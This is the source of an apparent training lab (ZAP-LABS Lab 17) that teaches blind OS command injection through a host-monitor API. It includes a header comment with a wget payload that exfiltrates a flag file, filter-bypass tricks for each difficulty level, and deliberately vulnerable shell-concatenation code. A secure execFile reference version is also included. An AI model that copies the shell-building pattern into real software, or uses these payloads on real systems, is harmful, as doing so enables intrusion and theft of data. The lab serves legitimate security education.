// ZAP-LABS · Lab 17 — Blind OS Command Injection ("Pulsecheck" host monitor).
//
// Pulsecheck schedules a background reachability check. `POST /api/monitor {host}` runs
// `nslookup <host>` by SHELLING OUT — but returns ONLY "scheduled", never the command output. So
// this is BLIND command injection: you can inject, but you can't see the result in the response.
// Two side channels the lab gives you:
//   • response TIMING — the check runs synchronously, so `sleep` delays the reply (time-based oracle).
//   • an in-lab OOB COLLECTOR — GET /collect?d=… records a beacon; the SPA polls /api/collected.
// Exfiltrate the flag (in /tmp/flag.txt) to the collector with an injected `wget`.
//
// SEC_LEVEL — every scored level (low/medium/high) is SOLVABLE; `impossible` is a secure reference:
//   low    — no filter → chain with `;`:  `; wget -qO- http://127.0.0.1:3000/collect?d=$(cat /tmp/flag.txt)`
//   medium — strips `;` and `&` → chain with a NEWLINE instead.
//   high   — strips `;`, `&`, `|`, and newlines → run wget via COMMAND SUBSTITUTION: `$(wget … )` —
//            its output is discarded but the HTTP beacon (the side effect) still fires.
//   impossible — no shell: `execFile('nslookup', [host])` → the host is one argv element, so nothing
//            else runs. (Also the fix: never build a shell command from user input.)
//
// The flag is injected per instance via FLAG. Files live under /tmp (writable tmpfs; rootfs stays
// read-only). The container is `isolated`, so the beacon reaches the in-lab collector but nothing on
// the internet.

import path from 'path';
import fs from 'fs';
import { exec as execCb, execFile as execFileCb } from 'child_process';
import Fastify from 'fastify';
import cookie from '@fastify/cookie';
import formbody from '@fastify/formbody';
import fstatic from '@fastify/static';
import { randomBytes } from 'crypto';

type Level = 'low' | 'medium' | 'high' | 'impossible';
const SEC_LEVEL = (['low', 'medium', 'high', 'impossible'].includes(process.env.SEC_LEVEL || '')
  ? process.env.SEC_LEVEL : 'low') as Level;
const PORT = Number(process.env.PORT || 3000);
const FLAG = process.env.FLAG || 'FLAG{blind_command_injection_local_dev}';
const PUBLIC_DIR = process.env.PUBLIC_DIR || path.join(process.cwd(), 'public');
const FLAG_FILE = process.env.FLAG_FILE || '/tmp/flag.txt';

function seedFiles() {
  fs.mkdirSync(path.dirname(FLAG_FILE), { recursive: true });
  fs.writeFileSync(FLAG_FILE, `${FLAG}\n`);
}

const RUN_OPTS = { timeout: 8000, maxBuffer: 1024 * 1024 } as const;

// Run a shell command string (the vulnerable path — child_process.exec uses `/bin/sh -c`). Resolves
// when the command finishes (so an injected `sleep` delays the reply). Output is intentionally
// DISCARDED — the caller returns nothing about it (blind).
function runShellBlind(cmd: string): Promise<void> {
  return new Promise((resolve) => {
    execCb(cmd, RUN_OPTS, () => resolve());
  });
}
// Run a program with an argv array — NO shell, so metacharacters in an arg are literal (the fix).
function runFileBlind(file: string, args: string[]): Promise<void> {
  return new Promise((resolve) => {
    execFileCb(file, args, RUN_OPTS, () => resolve());
  });
}

// Per-tier: run the (blind) diagnostic for a host. Nothing is returned about the output.
async function monitor(level: Level, host: string): Promise<void> {
  switch (level) {
    case 'low':
      return runShellBlind(`nslookup ${host}`);                       // raw concatenation
    case 'medium':
      return runShellBlind(`nslookup ${host.replace(/[;&]/g, '')}`);  // strip ; and &
    case 'high':
      return runShellBlind(`nslookup ${host.replace(/[;&|\n\r]/g, '')}`); // strip ; & | and newlines
    case 'impossible':
      return runFileBlind('nslookup', [host]);                        // no shell → literal argv
  }
}

// ── In-lab OOB collector: beacons the injected command sends land here. ──
interface Beacon { data: string; at: number; }
const beacons: Beacon[] = [];
const MAX_BEACONS = 200;

// ── Sessions (in-memory; capped). Only the throwaway `demo` account is meant to be known. ──
interface User { id: string; username: string; password: string; name: string; }
const USERS: User[] = [
  { id: 'u_demo', username: 'demo', password: 'demo123', name: 'Demo Ops' },
  { id: 'u_frey', username: 'j.frey', password: randomBytes(9).toString('hex'), name: 'Jo Frey' },
];
const userById = new Map(USERS.map((u) => [u.id, u]));
const sessions = new Map<string, string>();
const MAX_SESSIONS = 2000;
function cap<K, V>(m: Map<K, V>, max: number) { while (m.size > max) m.delete(m.keys().next().value as K); }

async function main() {
  seedFiles();

  const app = Fastify({ trustProxy: true, bodyLimit: 64 * 1024 });
  await app.register(cookie);
  await app.register(formbody);
  await app.register(fstatic, { root: PUBLIC_DIR, wildcard: false });

  const currentUser = (req: any): User | null => {
    const sid = req.cookies?.sid;
    if (!sid) return null;
    const uid = sessions.get(sid);
    return uid ? userById.get(uid) ?? null : null;
  };

  app.post('/api/login', async (req, reply) => {
    const b = (req.body || {}) as any;
    const u = USERS.find((x) => x.username === String(b.username ?? '').trim() && x.password === String(b.password ?? ''));
    if (!u) return reply.status(401).send({ ok: false, message: 'Invalid username or password.' });
    const sid = randomBytes(18).toString('hex');
    sessions.set(sid, u.id);
    cap(sessions, MAX_SESSIONS);
    reply.setCookie('sid', sid, { path: '/', httpOnly: true, sameSite: 'lax' });
    return { ok: true, user: { id: u.id, name: u.name, username: u.username } };
  });

  app.post('/api/logout', async (req, reply) => {
    const sid = req.cookies?.sid;
    if (sid) sessions.delete(sid);
    reply.clearCookie('sid', { path: '/' });
    return { ok: true };
  });

  app.get('/api/me', async (req, reply) => {
    const u = currentUser(req);
    if (!u) return reply.status(401).send({ ok: false, message: 'Not signed in.' });
    return { ok: true, user: { id: u.id, name: u.name, username: u.username } };
  });

  // ── The vulnerable BLIND monitor. Runs the shell command, returns only timing — never output. ──
  app.post('/api/monitor', async (req, reply) => {
    const u = currentUser(req);
    if (!u) return reply.status(401).send({ ok: false, message: 'Sign in to schedule a monitor.' });
    const host = String((req.body as any)?.host ?? '').slice(0, 512);
    if (!host) return reply.status(400).send({ ok: false, message: 'Provide a host.' });

    const t0 = Date.now();
    await monitor(SEC_LEVEL, host);           // runs synchronously; `sleep` delays this
    const ms = Date.now() - t0;
    // Blind: we return only that it ran + how long it took. NEVER the command output.
    return { ok: true, message: `Reachability check completed for "${host}".`, ms };
  });

  // In-lab out-of-band collector — the destination for an injected wget/curl beacon.
  app.get('/collect', async (req, reply) => {
    // Prefer ?d=; fall back to the raw query so odd characters (e.g. { }) still land.
    const q = req.query as any;
    const data = String(q?.d ?? req.url.split('?').slice(1).join('?') ?? '').slice(0, 2048);
    if (data) { beacons.push({ data, at: Date.now() }); while (beacons.length > MAX_BEACONS) beacons.shift(); }
    reply.type('text/plain').send('ok\n');
  });

  // The monitor panel polls this to show received beacons (the exfil channel).
  app.get('/api/collected', async (req, reply) => {
    const u = currentUser(req);
    if (!u) return reply.status(401).send({ ok: false, message: 'Sign in.' });
    return { ok: true, beacons: beacons.slice(-50).reverse() };
  });

  // Recon breadcrumb: blind shell-out + where the collector is + the flag file.
  app.get('/robots.txt', async (_req, reply) => {
    reply.type('text/plain').send(
      'User-agent: *\n' +
      'Disallow: /collect\n' +
      '# pulsecheck runs `nslookup <host>` on the shell but never shows the output (blind).\n' +
      '# beacons hit GET /collect?d=… on this origin (127.0.0.1:3000 inside the box). flag: /tmp/flag.txt\n',
    );
  });

  app.get('/healthz', async () => ({ ok: true, level: SEC_LEVEL }));

  app.setNotFoundHandler((req, reply) => {
    if (req.method === 'GET' && !req.url.startsWith('/api/')) {
      return reply.type('text/html').sendFile('index.html');
    }
    return reply.status(404).send({ ok: false, error: 'Not found' });
  });

  await app.listen({ port: PORT, host: '0.0.0.0' });
  app.log.info(`lab-17 blind-command-injection up on :${PORT} (SEC_LEVEL=${SEC_LEVEL})`);
}

main().catch((err) => { console.error(err); process.exit(1); });
